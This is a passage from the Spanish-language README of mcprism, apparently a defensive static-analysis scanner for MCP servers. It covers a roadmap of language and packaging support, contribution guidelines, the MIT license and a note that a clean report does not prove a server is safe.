- [x] Paquete WinGet
- [x] Fórmula de Homebrew
- [x] Paquete Nix
- [x] SAST de Rust para herramientas `rmcp`
- [x] Soporte SAST inicial para métodos `[McpServerTool]` del SDK oficial de C#
- [x] Seguimiento entre archivos de helpers de C# resueltos de forma única mediante llamadas a tipos concretos
- [x] Callbacks `server.addTool` del SDK de Kotlin y cadenas acotadas de helpers en el mismo archivo y entre importaciones
- [x] Análisis SAST inicial de handlers de herramientas del SDK Swift con `withMethodHandler(CallTool.self)`
- [x] Seguimiento entre archivos de helpers únicos de nivel superior en objetivos de Swift Package Manager
- [ ] Ampliar el análisis de flujo de datos para cubrir llamadas dinámicas, valores devueltos y grafos de objetos complejos; el seguimiento actual entre archivos y funciones auxiliares es limitado y varía según el lenguaje. [Detalles](../SAST.md)
- [ ] Entorno aislado integrado para sondeos en vivo

## Contribuir

Se agradecen issues y PR. Una buena aportación de regla es una comprobación de señal clara, determinista y con baja tasa de falsos positivos: añádela bajo `internal/rules`, asígnale un riesgo OWASP MCP e incluye una prueba. La estructura del código está en [docs/ARCHITECTURE.md](../ARCHITECTURE.md). Ejecuta `go vet ./... && go test ./...` antes de abrir una PR.

Para preguntas o compartir experiencias de uso, visita [GitHub Discussions](https://github.com/HUA503/mcprism/discussions).

## Licencia

[MIT](../../LICENSE) © mcprism contributors.

mcprism es una herramienta defensiva. Notifica riesgos; no prueba que un servidor sea seguro, y un informe limpio no es motivo para confiar en un servidor que no entiendes.

